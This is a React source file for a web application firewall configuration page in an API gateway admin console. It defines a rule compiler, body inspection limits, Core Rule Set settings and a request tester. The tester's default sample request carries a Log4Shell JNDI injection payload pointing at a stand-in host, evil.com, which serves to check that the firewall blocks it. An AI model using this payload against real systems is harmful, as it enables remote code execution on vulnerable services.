
class CompileButton extends Component {

  state = { error: null, msg: ' Compile' };

  compile = () => {
    fetch('/extensions/cloud-apim/extensions/waf/utils/_compile', {
      method: 'POST',
      credentials: 'include',
      headers: {
        Accept: 'application/json',
        'Content-Type': 'application/json',
      },
      body: JSON.stringify(this.props.rawValue)
    }).then(r => r.json()).then(r => {
      if (r.error) {
        this.setState({ error: r.error });
      } else if ((r.missing_rulesets || []).length > 0) {
        // it compiled, which is the misleading part: those references contribute nothing
        this.setState({ error: 'Compiled, but these rulesets do not exist: ' + r.missing_rulesets.join(', ') });
      } else if (r.warning) {
        // same shape of trap: it compiles, and part of what you configured is not in the program
        this.setState({ error: 'Compiled. ' + r.warning });
      } else {
        this.setState({ error: null, msg: ' Compilation successful !' });
        setTimeout(() => {
          this.setState({ msg: ' Compile' });
        }, 3000)
      }
    })
  }

  render() {
    return [
      React.createElement('div', { className: 'row mb-3' },
        React.createElement('label', { className: 'col-xs-12 col-sm-2 col-form-label' }, ''),
        React.createElement('div', { className: 'col-sm-10', style: { display: 'flex' } },
          React.createElement('button', {
            className: 'btn btn-sm btn-success',
            type: 'button',
            onClick: (e) => this.compile(),
          },  React.createElement('i', { className: 'fas fa-microchip' }, null), this.state.msg)
        )
      ),
      this.state.error && React.createElement('div', { className: 'row mb-3' },
        React.createElement('label', { className: 'col-xs-12 col-sm-2 col-form-label' }, ''),
        React.createElement('div', {className: 'col-sm-10', style: {display: 'flex'}},
          React.createElement('div', {className: 'alert alert-danger', role: 'alert' }, this.state.error)
        )
      ),
    ]
  }
}

class WafConfigTester extends Component {
  state = {
    calling: false,
    result: null,
    error: null,
    input: JSON.stringify({
      method: 'POST',
      uri: '/post',
      headers: {
        apikey: "${jndi:ldap://evil.com/a}",
        "content-length": "7",
        "host": "www.foo.bar",
        "content-type": "application/x-www-form-urlencoded",
        "user-agent": "curl/8.1.2",
        "accept": "*/*",
      },
      cookies: { foo: "bar" },
      query: { foo: "bar" },
      body: "foo=bar",
      protocol: "HTTP/1.1",
      status: null,
    }, null, 2),
  }

  send = () => {
    this.setState({ calling: true, result: null, error: null });
    fetch('/extensions/cloud-apim/extensions/waf/utils/_test', {
      method: 'POST',
      credentials: 'include',
      headers: {
        Accept: 'application/json',
        'Content-Type': 'application/json',
      },
      body: JSON.stringify({ ...this.props.rawValue, request: JSON.parse(this.state.input) })
    }).then(r => r.json()).then(r => {
      this.setState({ calling: false, result: JSON.stringify(r, null, 2), error: null });
    }).catch(ex => {
      this.setState({ calling: false, result: null, error: ex });
    })
  }

  render() {
    return [
      React.createElement('div', { className: 'row mb-3' },
        React.createElement('label', { className: 'col-xs-12 col-sm-2 col-form-label' }, ''),
        React.createElement('div', { className: 'col-sm-10', style: { display: 'flex' } },
          React.createElement('div', { style: { display: 'flex', width: '100%', flexDirection: 'column' }},
            React.createElement(MonacoInput, { height: 400, editorOnly: true, language: 'json', value: this.state.input, onChange: (e) => this.setState({ input: e.target.value }) }),
            React.createElement('div', { style: { display: 'flex', width: '100%', flexDirection: 'row', justifyContent: 'flex-end', padding: 10 } },
              React.createElement('button', { type: 'button', className: 'btn btn-sm btn-success', onClick: this.send, disabled: this.state.calling },
                React.createElement('i', { className: 'fas fa-play' }),
                React.createElement('span', null, ' Test'),
              ),
            ),
            this.state.result && React.createElement('div', { },
              React.createElement(MonacoInput, { height: 400, editorOnly: true, language: 'json', value: this.state.result }, ''),
            )
          )
        )
      )
    ];
  }
}

function MonacoRule(props) {
  const v = props.value[props.idx];
  let height = 150;
  if (v) {
    height = (v.split("\n").length * 19) + 10
  }
  height = Math.min(height, 600);
  return React.createElement(MonacoInput, { ...props, label: '', height: height, language: 'ini', value: props.value[props.idx], onChange: (it) => {
    props.value[props.idx] = it;
    props.onChange(props.value);
  } }, '')
}

function RulesetSelect(props) {
  return React.createElement(SelectInput, {
    label: '',
    value: props.value[props.idx],
    valuesFrom: '/bo/api/proxy/apis/waf.extensions.cloud-apim.com/v1/waf-rulesets',
    transformer: (i) => ({ label: i.enabled ? i.name : i.name + ' (disabled)', value: i.id }),
    onChange: (it) => {
      props.value[props.idx] = it;
      props.onChange(props.value);
    },
  }, null);
}

class WafConfigsPage extends Component {

  formSchema = {
    _loc: {
      type: 'location',
      props: {},
    },
    id: {
      type: 'string',
      disabled: true,
      props: { label: 'Id', placeholder: '---' }
    },
    name: {
      type: 'string',
      props: { label: 'Name', placeholder: 'My WAF Configuration' },
    },
    description: {
      type: 'string',
      props: { label: 'Description', placeholder: 'Description of the WAF configuration' },
    },
    metadata: {
      type: 'object',
      props: { label: 'Metadata' },
    },
    tags: {
      type: 'array',
      props: { label: 'Tags' },
    },
    enabled: {
      type: 'bool',
      props: { label: 'Enabled' },
    },
    block: {
      type: 'bool',
      props: { label: 'Block requests', help: 'Block requests when a rule matches' },
    },
    inspect_input_body: {
      type: 'bool',
      props: { label: 'Inspect input body', help: 'Inspect the request body' },
    },
    inspect_output_body: {
      type: 'bool',
      props: { label: 'Inspect output body', help: 'Inspect the response body' },
    },
    input_body_limit: {
      type: 'number',
      props: { label: 'Input body limit', placeholder: '2097152', suffix: 'bytes', help: 'Bytes of the request body buffered and inspected. Nothing beyond this is ever held in memory. Empty means the 2 MB default.' },
    },
    output_body_limit: {
      type: 'number',
      props: { label: 'Output body limit', placeholder: '2097152', suffix: 'bytes', help: 'Bytes of the response body buffered and inspected. Empty means the 2 MB default.' },
    },
    output_body_mimetypes: {
      type: 'array',
      props: { label: 'Output body MIME types', placeholder: 'text/html', help: 'Media types to inspect. Matched on the type alone, so charset parameters do not matter. A subtype wildcard like text/* works. Empty means every type.' },
    },
    oversize_body_action: {
      type: 'select',
      props: {
        label: 'Body over the limit',
        help: 'What to do when a body is longer than the limit, and so could not be fully inspected',
        possibleValues: [
          { label: 'Inspect the beginning, let it through', value: 'inspect_prefix' },
          { label: 'Reject the request', value: 'reject' },
        ],
      },
    },
    decompressed_input_body_limit: {
      type: 'number',
      props: { label: 'Decompressed body limit', placeholder: '67108864', suffix: 'bytes', help: 'What a compressed request body may expand to before it is refused. Empty means the 64 MiB default, 0 turns the limit off.' },
    },
    max_input_compression_ratio: {
      type: 'number',
      props: { label: 'Max compression ratio', placeholder: '100', help: 'How many times a compressed request body may expand, judged once it is past 1 MiB. Empty means 100, 0 turns the limit off.' },
    },
    undecodable_body_action: {
      type: 'select',
      props: {
        label: 'Body no rule can read',
        help: 'A request body in an encoding the WAF cannot decode (zstd, a chain of codings), or that does not parse as the JSON, the XML or the multipart its content type says',
        possibleValues: [
          { label: 'Reject the request', value: 'reject' },
          { label: 'Inspect it as it is', value: 'inspect_raw' },
        ],
      },
    },
    'crs.paranoia_level': {
      type: 'select',
      props: {
        label: 'Paranoia level',
        help:
          'How much of CRS runs. Each level adds rules that catch more and object more often — 1 is ' +
          'the default and is what most APIs should stay on. Leave empty to say nothing and let CRS ' +
          'choose (level 1).',
        possibleValues: [
          { label: 'Leave to CRS (level 1)', value: null },
          { label: '1 — the default: almost no false positives', value: 1 },
          { label: '2 — noticeably stricter, expect to tune', value: 2 },
          { label: '3 — high, for hardened endpoints only', value: 3 },
          { label: '4 — maximum, near-guaranteed false positives', value: 4 },
        ],
      },
    },
    'crs.detection_paranoia_level': {
      type: 'select',
      props: {
        label: 'Detection paranoia level',
        help:
          'Runs the rules up to this level without letting them affect the verdict. Set it above the ' +
          'paranoia level to see what raising it would cost before you pay it. It may never be lower.',
        possibleValues: [
          { label: 'Same as the paranoia level', value: null },
          { label: '1', value: 1 },
          { label: '2', value: 2 },
          { label: '3', value: 3 },
          { label: '4', value: 4 },
        ],
      },
    },
    'crs.inbound_anomaly_threshold': {
      type: 'number',
      props: {
        label: 'Inbound anomaly threshold',
        placeholder: '5',
        help:
          'The score a request has to reach before CRS denies it. Higher means more tolerant: 5 is the ' +
          'CRS default, and raising it to 10 or 15 is the usual first move on a noisy deployment. Empty ' +
          'means the default.',
      },
    },
    'crs.outbound_anomaly_threshold': {
      type: 'number',
      props: { label: 'Outbound anomaly threshold', placeholder: '4', help: 'The same, for responses. Empty means the CRS default of 4.' },
    },
    'crs.early_blocking': {
      type: 'bool',
      props: {
        label: 'Early blocking',
        help:
          'Lets CRS deny at the end of phase 1 when the score is already over the threshold, instead of ' +
          'waiting for the body. Cheaper, and it gives up the rules that need the body to decide.',
      },
    },
    rulesets: {
      type: 'array',
      props: {
        label: 'Rulesets',
        component: RulesetSelect,
        help: 'Applied in this order, before the inline rules below',
      },
    },
    rules: {
      type: 'array',
      props: { component: MonacoRule },
    },
    compile: {
      type: CompileButton,
      props: {}
    },
    test: {
      type: WafConfigTester,
      props: {}
    }
  };

  columns = [
    {
      title: 'Name',
      filterId: 'name',
      content: (item) => item.name,
    },
    {
      title: 'Enabled',
      filterId: 'enabled',
      content: (item) => item.enabled ? 'Yes' : 'No',
      style: { textAlign: 'center', width: 80 },
    },
    {
      title: 'Block',
      filterId: 'block',
      content: (item) => item.block ? 'Yes' : 'No',
      style: { textAlign: 'center', width: 80 },
    },
  ];

  formFlow = [
    '_loc',
    'id',
    'name',
    'description',
    '>>>Metadata and tags',
    'tags',
    'metadata',
    '<<<Configuration',
    'enabled',
    'block',
    '>>>Request inspection',
    'inspect_input_body',
    'input_body_limit',
    '>>>Response inspection',
    'inspect_output_body',
    'output_body_limit',
    'output_body_mimetypes',
    '>>>Body limits',
    'oversize_body_action',
    'decompressed_input_body_limit',
    'max_input_compression_ratio',
    'undecodable_body_action',
    '>>>Core Rule Set',
    'crs.paranoia_level',
    'crs.detection_paranoia_level',
    'crs.inbound_anomaly_threshold',
    'crs.outbound_anomaly_threshold',
    'crs.early_blocking',
    '<<<Rules',
    'rulesets',
    'rules',
    'compile',
    '>>>Test',
    'test'
  ];

  componentDidMount() {
    this.props.setTitle(`WAF Configurations`);
  }

  client = BackOfficeServices.apisClient('waf.extensions.cloud-apim.com', 'v1', 'waf-configs');

  render() {
    return (
      React.createElement(Table, {
        parentProps: this.props,
        selfUrl: "extensions/cloud-apim/waf/wafconfigs",
        defaultTitle: "All WAF configurations",
        defaultValue: () => {
          return {
            id: 'waf-config_' + uuid(),
            name: 'New WAF Configuration',
            description: 'A new WAF configuration',
            tags: [],
            metadata: {},
            enabled: true,
            block: true,
            inspect_input_body: true,
            inspect_output_body: true,
            input_body_limit: null,
            output_body_limit: null,
            output_body_mimetypes: [],
            oversize_body_action: 'inspect_prefix',
            decompressed_input_body_limit: null,
            max_input_compression_ratio: null,
            undecodable_body_action: 'reject',
            rulesets: [],
            rules: [
              "@import_preset crs",
              "SecRuleEngine On",
            ],
          }
        },
        itemName: "WAF Configuration",
        formSchema: this.formSchema,
        formFlow: this.formFlow,
        columns: this.columns,
        stayAfterSave: true,
        fetchItems: (paginationState) => this.client.findAll(),
        updateItem: this.client.update,
        deleteItem: this.client.delete,
        createItem: this.client.create,
        navigateTo: (item) => {
          window.location = `/bo/dashboard/extensions/cloud-apim/waf/wafconfigs/edit/${item.id}`
        },
        itemUrl: (item) => `/bo/dashboard/extensions/cloud-apim/waf/wafconfigs/edit/${item.id}`,
        showActions: true,
        showLink: true,
        rowNavigation: true,
        extractKey: (item) => item.id,
        export: true,
        kubernetesKind: "waf.extensions.cloud-apim.com/WafConfig",
      }, null)
    );
  }
}
